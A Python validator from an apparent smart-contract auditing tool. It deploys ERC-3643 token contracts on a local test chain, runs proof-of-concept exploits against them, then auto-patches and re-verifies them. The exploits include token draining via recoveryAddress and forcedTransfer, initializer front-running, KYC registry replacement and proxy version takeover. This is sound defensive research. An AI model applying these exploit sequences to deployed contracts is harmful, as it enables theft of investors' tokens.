"""
Part B Validator & CEGIS Patcher for the Official ERC-3643 (T-REX v4.1.3) Production Standard.
Compiles unmodified official ERC-3643 v4.1.3 contracts + real `@onchain-id/solidity` Identity
contracts using `solc 0.8.17 --optimize`, deploys them onto `py-evm`, and executes:
  1. Live PyEVM PoC for the REAL unmodified upstream ERC-3643 v4.1.3 audit finding:
     `Token.recoveryAddress` omits `address(_tokenIdentityRegistry.identity(_lostWallet)) == _investorOnchainID`,
     allowing a rogue Agent to drain a victim's real ERC-3643 tokens into an unrelated ONCHAINID!
  2. Live PyEVM PoC for bare upgradeable implementation `Token.init(...)` front-running.
  3. Live PyEVM PoCs for all 5 Part B official production variants (`O01`–`O05`):
     - O01: AgentRoleUpgradeable.addAgent -> Token.forcedTransfer (2-Tx Escalation)
     - O02: Token.setIdentityRegistry role confusion -> KYC Bypass (2-Tx Escalation)
     - O03: IdentityRegistryStorage.modifyStoredIdentity storage hijack
     - O04: TREXImplementationAuthority.useTREXVersion proxy authority takeover
     - O05: TREXGateway.addDeployer custom-error inline guard bypass
  4. Multi-file CEGIS 4-Gate Automated Patch Synthesis & Formal Verification directly on the
     official ERC-3643 v4.1.3 codebase (including patching official `Token.sol:recoveryAddress`!).
"""
import difflib
import json
import re
import shutil
import subprocess
import tempfile
from pathlib import Path
from typing import Any, Dict, List, Optional

from eth_tester import EthereumTester, PyEVMBackend
from web3 import EthereumTesterProvider, Web3

from privilegerwa.detector import UnauthorizedControlPathDetector
from privilegerwa.extractor import PrivilegeGraphExtractor, resolve_solc_config
from privilegerwa.reasoner import AIRolePermissionReasoner

ONE_TOKEN = 10**18
INITIAL_VICTIM_BALANCE = 1000 * ONE_TOKEN
ROOT_DIR = Path(__file__).resolve().parent.parent
OFFICIAL_DIR = ROOT_DIR / "contracts/erc3643_official"
IDENTITY_SOL = OFFICIAL_DIR / "vendor/@onchain-id/solidity/contracts/Identity.sol"


class OfficialERC3643Validator:
    """
    Compiles, deploys, exploits, and CEGIS-patches real official ERC-3643 v4.1.3 contracts on PyEVM.
    """

    def __init__(self, target_path: str):
        self.target_path = str(Path(target_path).resolve())
        self.stem = Path(self.target_path).stem
        self.solc_cfg = resolve_solc_config(self.target_path)
        self.compiled_contracts: Dict[str, Dict[str, Any]] = {}

    def compile_official_suite(self) -> Dict[str, Dict[str, Any]]:
        if self.compiled_contracts:
            return self.compiled_contracts

        cmd = [self.solc_cfg["solc_bin"], "--optimize", "--combined-json", "abi,bin"]
        for rm in self.solc_cfg["solc_remaps"]:
            cmd.append(rm)
        cmd.append(self.target_path)
        if IDENTITY_SOL.exists():
            cmd.append(str(IDENTITY_SOL))

        proc = subprocess.run(cmd, capture_output=True, text=True, check=True)
        data = json.loads(proc.stdout)

        compiled: Dict[str, Dict[str, Any]] = {}
        for key, val in data.get("contracts", {}).items():
            c_name = key.split(":")[-1]
            abi = val.get("abi", [])
            if isinstance(abi, str):
                abi = json.loads(abi)
            compiled[c_name] = {
                "abi": abi,
                "bin": val.get("bin", ""),
            }
        self.compiled_contracts = compiled
        return compiled

    def _deploy_official_ecosystem(self) -> Dict[str, Any]:
        """
        Deploys the real official ERC-3643 v4.1.3 contracts + real OnchainID `Identity`
        contracts onto an in-memory PyEVM instance and wires all initializers, roles,
        bindings, and investor balances.
        """
        compiled = self.compile_official_suite()
        tester = EthereumTester(backend=PyEVMBackend())
        w3 = Web3(EthereumTesterProvider(tester))

        accounts = w3.eth.accounts
        owner = accounts[0]
        agent = accounts[1]
        victim = accounts[2]
        attacker = accounts[3]
        attacker_new_wallet = accounts[4]
        unverified_wallet = accounts[5]
        legit_new_wallet = accounts[6]

        def deploy(c_name: str, args: list = None, sender: str = owner):
            c_meta = compiled[c_name]
            cls = w3.eth.contract(abi=c_meta["abi"], bytecode=c_meta["bin"])
            tx_hash = cls.constructor(*(args or [])).transact({"from": sender})
            receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
            return w3.eth.contract(address=receipt.contractAddress, abi=c_meta["abi"])

        # Deploy real official ERC-3643 v4.1.3 contracts
        topics_reg = deploy("ClaimTopicsRegistry")
        issuers_reg = deploy("TrustedIssuersRegistry")
        id_storage = deploy("IdentityRegistryStorage")
        id_reg = deploy("IdentityRegistry")
        compliance = deploy("ModularCompliance")
        token = deploy("Token")

        # Initialize each upgradeable contract cleanly as `owner`
        topics_reg.functions.init().transact({"from": owner})
        issuers_reg.functions.init().transact({"from": owner})
        id_storage.functions.init().transact({"from": owner})
        id_reg.functions.init(issuers_reg.address, topics_reg.address, id_storage.address).transact({"from": owner})
        compliance.functions.init().transact({"from": owner})
        token.functions.init(
            id_reg.address,
            compliance.address,
            "Official ERC-3643 RWA Bond",
            "ORWA",
            18,
            owner,
        ).transact({"from": owner})

        # Bind IdentityRegistry to IdentityRegistryStorage (calls internal addAgent as owner)
        id_storage.functions.bindIdentityRegistry(id_reg.address).transact({"from": owner})

        # Grant operational Agent roles
        id_reg.functions.addAgent(agent).transact({"from": owner})
        id_reg.functions.addAgent(token.address).transact({"from": owner})
        token.functions.addAgent(agent).transact({"from": owner})
        token.functions.unpause().transact({"from": agent})

        # Deploy REAL @onchain-id/solidity `Identity` smart contracts!
        # victim_identity: managed by `victim` (and add `legit_new_wallet` as management key 1 for legitimate recovery test)
        victim_oid = deploy("Identity", [victim, False], sender=victim)
        legit_key_hash = Web3.keccak(
            w3.codec.encode(["address"], [legit_new_wallet])
        )
        victim_oid.functions.addKey(legit_key_hash, 1, 1).transact({"from": victim})

        # attacker_identity: managed by `attacker_new_wallet` (so keyHasPurpose(attackerNewWallet, 1) == TRUE!)
        attacker_oid = deploy("Identity", [attacker_new_wallet, False], sender=attacker)

        # Register real ONCHAINID identities in official IdentityRegistry
        id_reg.functions.registerIdentity(victim, victim_oid.address, 840).transact({"from": agent})
        id_reg.functions.registerIdentity(attacker, attacker_oid.address, 840).transact({"from": agent})

        # Mint 1,000 real ERC-3643 tokens to `victim`
        token.functions.mint(victim, INITIAL_VICTIM_BALANCE).transact({"from": agent})

        # Deploy TREXImplementationAuthority & TREXGateway for governance/proxy tests
        ia = deploy("TREXImplementationAuthority", [True, "0x0000000000000000000000000000000000000000", "0x0000000000000000000000000000000000000000"])
        v1 = (4, 1, 3)
        trex_addrs = (token.address, topics_reg.address, id_reg.address, id_storage.address, issuers_reg.address, compliance.address)
        ia.functions.addAndUseTREXVersion(v1, trex_addrs).transact({"from": owner})
        # Also register a second version v2 = (4, 1, 4) so useTREXVersion can be tested
        v2 = (4, 1, 4)
        ia.functions.addTREXVersion(v2, trex_addrs).transact({"from": owner})

        gateway = deploy("TREXGateway", [owner, False])

        return {
            "w3": w3,
            "compiled": compiled,
            "deploy": deploy,
            "contracts": {
                "ClaimTopicsRegistry": topics_reg,
                "TrustedIssuersRegistry": issuers_reg,
                "IdentityRegistryStorage": id_storage,
                "IdentityRegistry": id_reg,
                "ModularCompliance": compliance,
                "Token": token,
                "TREXImplementationAuthority": ia,
                "TREXGateway": gateway,
                "victim_oid": victim_oid,
                "attacker_oid": attacker_oid,
            },
            "actors": {
                "owner": owner,
                "agent": agent,
                "victim": victim,
                "attacker": attacker,
                "attacker_new_wallet": attacker_new_wallet,
                "unverified_wallet": unverified_wallet,
                "legit_new_wallet": legit_new_wallet,
            },
        }

    @staticmethod
    def _record_tx(w3: Web3, step: str, caller_role: str, caller: str, contract: str, call_str: str, tx_fn) -> Dict[str, Any]:
        tx_hash = tx_fn.transact({"from": caller})
        receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
        h = receipt.transactionHash.hex()
        if not h.startswith("0x"):
            h = "0x" + h
        return {
            "tx_step": step,
            "caller_role": caller_role,
            "caller_address": caller,
            "target_contract": contract,
            "function_call": call_str,
            "tx_hash": h,
            "block_number": int(receipt.blockNumber),
            "gas_used": int(receipt.gasUsed),
            "status": "SUCCESS" if receipt.status == 1 else "REVERTED",
        }

    def execute_official_poc(self, target_full_name: str, vuln_type: str = "") -> Dict[str, Any]:
        """Executes live PyEVM PoCs against real official ERC-3643 v4.1.3 contracts."""
        env = self._deploy_official_ecosystem()
        w3 = env["w3"]
        c = env["contracts"]
        a = env["actors"]
        deploy = env["deploy"]

        token = c["Token"]
        id_reg = c["IdentityRegistry"]
        id_storage = c["IdentityRegistryStorage"]
        ia = c["TREXImplementationAuthority"]
        gateway = c["TREXGateway"]
        victim_oid = c["victim_oid"]
        attacker_oid = c["attacker_oid"]

        txs: List[Dict[str, Any]] = []
        pre: Dict[str, Any] = {}
        post: Dict[str, Any] = {}
        inv = ""
        ok = False

        try:
            # 1. REAL UPSTREAM AUDIT FINDING: Official Token.recoveryAddress missing lost-wallet ONCHAINID binding!
            if target_full_name == "Token.recoveryAddress":
                pre = {
                    "victim_stored_onchain_id": id_reg.functions.identity(a["victim"]).call(),
                    "attacker_onchain_id": attacker_oid.address,
                    "onchain_ids_match": id_reg.functions.identity(a["victim"]).call() == attacker_oid.address,
                    "victim_balance_rwa": token.functions.balanceOf(a["victim"]).call() / ONE_TOKEN,
                    "attacker_new_wallet_balance_rwa": token.functions.balanceOf(a["attacker_new_wallet"]).call() / ONE_TOKEN,
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "agent (rogue operational agent)",
                        a["agent"],
                        "Token",
                        f"recoveryAddress(victim={a['victim'][:10]}.., attackerNewWallet={a['attacker_new_wallet'][:10]}.., attackerOnchainID={attacker_oid.address[:10]}..)",
                        token.functions.recoveryAddress(
                            a["victim"], a["attacker_new_wallet"], attacker_oid.address
                        ),
                    )
                )
                post = {
                    "victim_balance_rwa": token.functions.balanceOf(a["victim"]).call() / ONE_TOKEN,
                    "attacker_new_wallet_balance_rwa": token.functions.balanceOf(a["attacker_new_wallet"]).call() / ONE_TOKEN,
                }
                ok = post["attacker_new_wallet_balance_rwa"] == 1000.0
                inv = (
                    "REAL UPSTREAM ERC-3643 v4.1.3 FINDING: Token.recoveryAddress verified keyHasPurpose(newWallet, 1) "
                    "on attackerOnchainID but NEVER verified identityRegistry.identity(victim) == _investorOnchainID, "
                    "allowing a rogue Agent to drain 1,000 real tokens into a completely unrelated ONCHAINID!"
                )

            # 2. REAL UPSTREAM PROXY FINDING: Bare uninitialized Token implementation init() front-run
            elif target_full_name == "Token.init":
                bare_token = deploy("Token", sender=a["owner"])
                attacker_comp = deploy("ModularCompliance", sender=a["attacker"])
                attacker_comp.functions.init().transact({"from": a["attacker"]})
                pre = {
                    "bare_implementation_owner": bare_token.functions.owner().call(),
                    "attacker": a["attacker"],
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "public (attacker front-running bare implementation)",
                        a["attacker"],
                        "Token",
                        "init(idReg, attackerCompliance, 'Hijacked', 'HJK', 18, attacker)",
                        bare_token.functions.init(
                            id_reg.address, attacker_comp.address, "Hijacked", "HJK", 18, a["attacker"]
                        ),
                    )
                )
                post = {
                    "bare_implementation_owner": bare_token.functions.owner().call(),
                }
                ok = post["bare_implementation_owner"] == a["attacker"]
                inv = "Bare official Token implementation omits _disableInitializers(), allowing any caller to call init() and seize owner()."

            # 3. O01: Unprotected AgentRoleUpgradeable.addAgent -> Token.forcedTransfer (2-Tx)
            elif target_full_name in ("Token.addAgent", "IdentityRegistry.addAgent", "IdentityRegistryStorage.addAgent"):
                pre = {
                    "attacker_is_agent": token.functions.isAgent(a["attacker"]).call(),
                    "victim_balance_rwa": token.functions.balanceOf(a["victim"]).call() / ONE_TOKEN,
                    "attacker_balance_rwa": token.functions.balanceOf(a["attacker"]).call() / ONE_TOKEN,
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "public (attacker)",
                        a["attacker"],
                        "Token",
                        f"addAgent(attacker={a['attacker'][:10]}..)",
                        token.functions.addAgent(a["attacker"]),
                    )
                )
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx2",
                        "attacker (escalated to agent)",
                        a["attacker"],
                        "Token",
                        f"forcedTransfer(victim={a['victim'][:10]}.., attacker={a['attacker'][:10]}.., 1000e18)",
                        token.functions.forcedTransfer(a["victim"], a["attacker"], INITIAL_VICTIM_BALANCE),
                    )
                )
                post = {
                    "attacker_is_agent": token.functions.isAgent(a["attacker"]).call(),
                    "victim_balance_rwa": token.functions.balanceOf(a["victim"]).call() / ONE_TOKEN,
                    "attacker_balance_rwa": token.functions.balanceOf(a["attacker"]).call() / ONE_TOKEN,
                }
                ok = post["attacker_is_agent"] and post["attacker_balance_rwa"] == 1000.0
                inv = "2-Tx escalation on official ERC-3643 AgentRoleUpgradeable: attacker self-granted Agent in Tx1 and drained 1,000 real tokens in Tx2."

            # 4. O02: Official Token.setIdentityRegistry weakened to onlyAgent -> KYC bypass (2-Tx)
            elif target_full_name == "Token.setIdentityRegistry":
                rogue_storage = deploy("IdentityRegistryStorage", sender=a["agent"])
                rogue_storage.functions.init().transact({"from": a["agent"]})
                rogue_ir = deploy("IdentityRegistry", sender=a["agent"])
                rogue_ir.functions.init(
                    c["TrustedIssuersRegistry"].address,
                    c["ClaimTopicsRegistry"].address,
                    rogue_storage.address,
                ).transact({"from": a["agent"]})
                rogue_storage.functions.bindIdentityRegistry(rogue_ir.address).transact({"from": a["agent"]})
                rogue_ir.functions.addAgent(a["agent"]).transact({"from": a["agent"]})
                rogue_ir.functions.registerIdentity(a["unverified_wallet"], attacker_oid.address, 840).transact({"from": a["agent"]})

                pre = {
                    "token_identity_registry": token.functions.identityRegistry().call(),
                    "unverified_in_legit_registry": id_reg.functions.isVerified(a["unverified_wallet"]).call(),
                    "unverified_balance_rwa": token.functions.balanceOf(a["unverified_wallet"]).call() / ONE_TOKEN,
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "agent (rogue operational agent)",
                        a["agent"],
                        "Token",
                        f"setIdentityRegistry(rogueIR={rogue_ir.address[:10]}..)",
                        token.functions.setIdentityRegistry(rogue_ir.address),
                    )
                )
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx2",
                        "agent (rogue operational agent)",
                        a["agent"],
                        "Token",
                        f"forcedTransfer(victim={a['victim'][:10]}.., unverifiedWallet={a['unverified_wallet'][:10]}.., 1000e18)",
                        token.functions.forcedTransfer(a["victim"], a["unverified_wallet"], INITIAL_VICTIM_BALANCE),
                    )
                )
                post = {
                    "token_identity_registry": token.functions.identityRegistry().call(),
                    "unverified_balance_rwa": token.functions.balanceOf(a["unverified_wallet"]).call() / ONE_TOKEN,
                }
                ok = post["unverified_balance_rwa"] == 1000.0
                inv = "Role confusion on official Token.setIdentityRegistry: operational Agent replaced Owner-governed KYC registry in Tx1 and drained 1,000 tokens to non-KYC wallet in Tx2."

            # 5. O03: Official IdentityRegistryStorage.modifyStoredIdentity missing onlyAgent
            elif target_full_name == "IdentityRegistryStorage.modifyStoredIdentity":
                pre = {
                    "victim_stored_onchain_id": id_storage.functions.storedIdentity(a["victim"]).call(),
                    "attacker_onchain_id": attacker_oid.address,
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "public (attacker)",
                        a["attacker"],
                        "IdentityRegistryStorage",
                        f"modifyStoredIdentity(victim={a['victim'][:10]}.., attackerOnchainID={attacker_oid.address[:10]}..)",
                        id_storage.functions.modifyStoredIdentity(a["victim"], attacker_oid.address),
                    )
                )
                post = {
                    "victim_stored_onchain_id": id_storage.functions.storedIdentity(a["victim"]).call(),
                }
                ok = post["victim_stored_onchain_id"] == attacker_oid.address
                inv = "Unprivileged caller directly overwrote victim's ONCHAINID in official IdentityRegistryStorage."

            # 6. O04: Official TREXImplementationAuthority.useTREXVersion missing onlyOwner (Proxy Takeover!)
            elif target_full_name == "TREXImplementationAuthority.useTREXVersion":
                pre = {
                    "current_trex_version": list(ia.functions.getCurrentVersion().call()),
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "public (attacker)",
                        a["attacker"],
                        "TREXImplementationAuthority",
                        "useTREXVersion((4, 1, 4))",
                        ia.functions.useTREXVersion((4, 1, 4)),
                    )
                )
                post = {
                    "current_trex_version": list(ia.functions.getCurrentVersion().call()),
                }
                ok = post["current_trex_version"] == [4, 1, 4]
                inv = "Unprivileged caller hijacked active proxy implementation version in official TREXImplementationAuthority!"

            # 7. O05: Official TREXGateway.addDeployer missing custom-error inline guard
            elif target_full_name == "TREXGateway.addDeployer":
                pre = {
                    "attacker_is_deployer": gateway.functions.isDeployer(a["attacker"]).call(),
                }
                txs.append(
                    self._record_tx(
                        w3,
                        "Tx1",
                        "public (attacker)",
                        a["attacker"],
                        "TREXGateway",
                        f"addDeployer(attacker={a['attacker'][:10]}..)",
                        gateway.functions.addDeployer(a["attacker"]),
                    )
                )
                post = {
                    "attacker_is_deployer": gateway.functions.isDeployer(a["attacker"]).call(),
                }
                ok = post["attacker_is_deployer"] is True
                inv = "Unprivileged caller self-registered as institutional deployer in official TREXGateway after inline OnlyAdminCall() guard removal."

        except Exception as exc:
            return {
                "reachable": False,
                "verdict": "UNREACHABLE_REVERTED",
                "error": str(exc),
                "transactions": txs,
                "pre_state": pre,
                "post_state": post,
            }

        return {
            "reachable": ok,
            "verdict": "VERIFIED_EXPLOITABLE" if ok else "UNREACHABLE_REVERTED",
            "invariant_violated": inv,
            "transactions": txs,
            "pre_state": pre,
            "post_state": post,
        }

    def verify_official_regression_suite(self) -> List[Dict[str, Any]]:
        """Positive functional regression tests on official ERC-3643 v4.1.3 contracts."""
        env = self._deploy_official_ecosystem()
        c = env["contracts"]
        a = env["actors"]
        token = c["Token"]
        victim_oid = c["victim_oid"]
        gateway = c["TREXGateway"]

        tests = [
            (
                "Official-Reg-1: Legitimate Agent forcedTransfer",
                lambda: token.functions.forcedTransfer(a["victim"], a["attacker"], 100 * ONE_TOKEN).transact({"from": a["agent"]}),
            ),
            (
                "Official-Reg-2: Legitimate Verified Investor transfer",
                lambda: token.functions.transfer(a["attacker"], 50 * ONE_TOKEN).transact({"from": a["victim"]}),
            ),
            (
                "Official-Reg-3: Legitimate Agent batchMint",
                lambda: token.functions.batchMint([a["attacker"]], [25 * ONE_TOKEN]).transact({"from": a["agent"]}),
            ),
            (
                "Official-Reg-4: Legitimate Agent recoveryAddress with MATCHING victim ONCHAINID",
                lambda: token.functions.recoveryAddress(
                    a["victim"], a["legit_new_wallet"], victim_oid.address
                ).transact({"from": a["agent"]}),
            ),
            (
                "Official-Reg-5: Legitimate Owner adds Deployer on TREXGateway",
                lambda: gateway.functions.addDeployer(a["agent"]).transact({"from": a["owner"]}),
            ),
        ]

        out = []
        for label, fn in tests:
            passed, err = True, ""
            try:
                fn()
            except Exception as exc:
                passed, err = False, str(exc)
            out.append({"test": label, "passed": passed, "error": err})
        return out

    def cegis_patch_official_finding(
        self,
        finding: Dict[str, Any],
        func_meta: Dict[str, Any],
        export_dir: Optional[str] = None,
    ) -> Dict[str, Any]:
        """
        Multi-file CEGIS Automated Patch Synthesizer for Official ERC-3643 v4.1.3!
        Patches the exact declaring upstream `.sol` file inside an isolated temp workspace
        and verifies all 4 gates:
          Gate 1: `solc 0.8.17` compile
          Gate 2: Slither re-extraction confirms violation eliminated
          Gate 3: PyEVM Exploit Replay REVERTS
          Gate 4: 5/5 Official Functional Regression Tests PASS
        """
        src_file = Path(func_meta["source_file"]).resolve()
        orig_snippet = func_meta.get("source_code", "")
        if not src_file.exists() or not orig_snippet:
            return {"cegis_verified": False, "status": "MISSING_SOURCE_SLICE"}

        file_text = src_file.read_text()
        if orig_snippet not in file_text:
            return {"cegis_verified": False, "status": "SOURCE_MISMATCH"}

        full_name = finding["full_name"]
        vtype = finding["vulnerability_type"]
        patched_snippet = orig_snippet
        strategy = ""

        if full_name == "Token.recoveryAddress" and vtype == "MISSING_IDENTITY_OR_COMPLIANCE_CHECK":
            strategy = "acfix_official_onchainid_binding_infill"
            guard_stmt = (
                '        require(\n'
                '            address(_tokenIdentityRegistry.identity(_lostWallet)) == _investorOnchainID,\n'
                '            "investor ONCHAINID does not match lost wallet"\n'
                '        );'
            )
            brace = orig_snippet.find("{")
            patched_snippet = orig_snippet[: brace + 1] + "\n" + guard_stmt + orig_snippet[brace + 1 :]
        elif full_name == "TREXGateway.addDeployer":
            strategy = "acfix_official_custom_error_guard_infill"
            guard_stmt = (
                "        if(!isAgent(msg.sender) && msg.sender != owner()) {\n"
                "            revert OnlyAdminCall();\n"
                "        }"
            )
            brace = orig_snippet.find("{")
            patched_snippet = orig_snippet[: brace + 1] + "\n" + guard_stmt + orig_snippet[brace + 1 :]
        else:
            exp_role = finding["expected_roles"][0]
            mod = "onlyOwner" if exp_role == "owner" else "onlyAgent"
            strategy = f"acfix_official_modifier_infill({mod})"
            brace = orig_snippet.find("{")
            header = orig_snippet[:brace]
            body = orig_snippet[brace:]
            if re.search(r"\b(onlyOwnerOrAgent|onlyOwner|onlyAgent)\b", header):
                new_header = re.sub(r"\b(onlyOwnerOrAgent|onlyOwner|onlyAgent)\b", mod, header, count=1)
            elif "returns" in header:
                new_header = re.sub(r"\breturns\b", f"{mod} returns", header, count=1)
            else:
                new_header = header.rstrip() + f" {mod} "
            patched_snippet = new_header + body

        new_file_text = file_text.replace(orig_snippet, patched_snippet, 1)

        # Build isolated temp workspace mirroring the official multi-file tree
        suite_root = Path(self.target_path).parent
        rel_mutated = src_file.relative_to(suite_root)

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            shutil.copytree(suite_root / "contracts", tmp_root / "contracts")
            tmp_entry = tmp_root / Path(self.target_path).name
            shutil.copy2(self.target_path, tmp_entry)
            (tmp_root / rel_mutated).write_text(new_file_text)

            # Gate 1: Compile patched official suite with solc 0.8.17
            val = OfficialERC3643Validator(str(tmp_entry))
            try:
                val.compile_official_suite()
            except Exception as exc:
                return {"cegis_verified": False, "status": f"SOLC_COMPILE_FAILED: {exc}"}

            # Gate 2: Re-extract via Slither & verify finding is gone
            ext = PrivilegeGraphExtractor(str(tmp_entry))
            ext_data = ext.extract()
            reasoner = AIRolePermissionReasoner(
                policy_path=str(ROOT_DIR / "benchmark/official_erc3643_policy.json")
            )
            inferred = reasoner.infer_permissions(ext_data)
            det = UnauthorizedControlPathDetector(ext_data, inferred, privilege_graph=ext.graph).detect()
            still_flagged = any(
                f["full_name"] == full_name and f["vulnerability_type"] == vtype
                for f in det["findings"]
            )
            gate2_ok = not still_flagged

            # Gate 3: Replay original exploit on patched official contracts — MUST REVERT!
            replay = val.execute_official_poc(full_name, vtype)
            gate3_ok = not replay.get("reachable", False)

            # Gate 4: Official 5-test functional regression suite — MUST PASS!
            regs = val.verify_official_regression_suite()
            gate4_ok = all(r["passed"] for r in regs)

            unified_diff = "".join(
                difflib.unified_diff(
                    file_text.splitlines(keepends=True),
                    new_file_text.splitlines(keepends=True),
                    fromfile=f"a/{rel_mutated}",
                    tofile=f"b/{rel_mutated}",
                )
            )
            patch_path = None
            if export_dir and gate2_ok and gate3_ok and gate4_ok:
                pdir = Path(export_dir) / "patches_official"
                pdir.mkdir(parents=True, exist_ok=True)
                pp = pdir / f"Patch_{self.stem}_{finding['function']}.diff"
                pp.write_text(unified_diff)
                patch_path = str(pp)

            return {
                "cegis_verified": gate2_ok and gate3_ok and gate4_ok,
                "status": "CEGIS_VERIFIED_REPAIRED" if (gate2_ok and gate3_ok and gate4_ok) else "CEGIS_GATE_FAILED",
                "target_function": full_name,
                "patched_source_file": str(rel_mutated),
                "strategy": strategy,
                "gate1_solc_0817_compile": True,
                "gate2_slither_violation_eliminated": gate2_ok,
                "gate3_pyevm_exploit_reverted": gate3_ok,
                "gate4_official_regression_passed": f"{sum(1 for r in regs if r['passed'])}/{len(regs)}",
                "unified_diff": unified_diff,
                "patch_file_path": patch_path,
            }
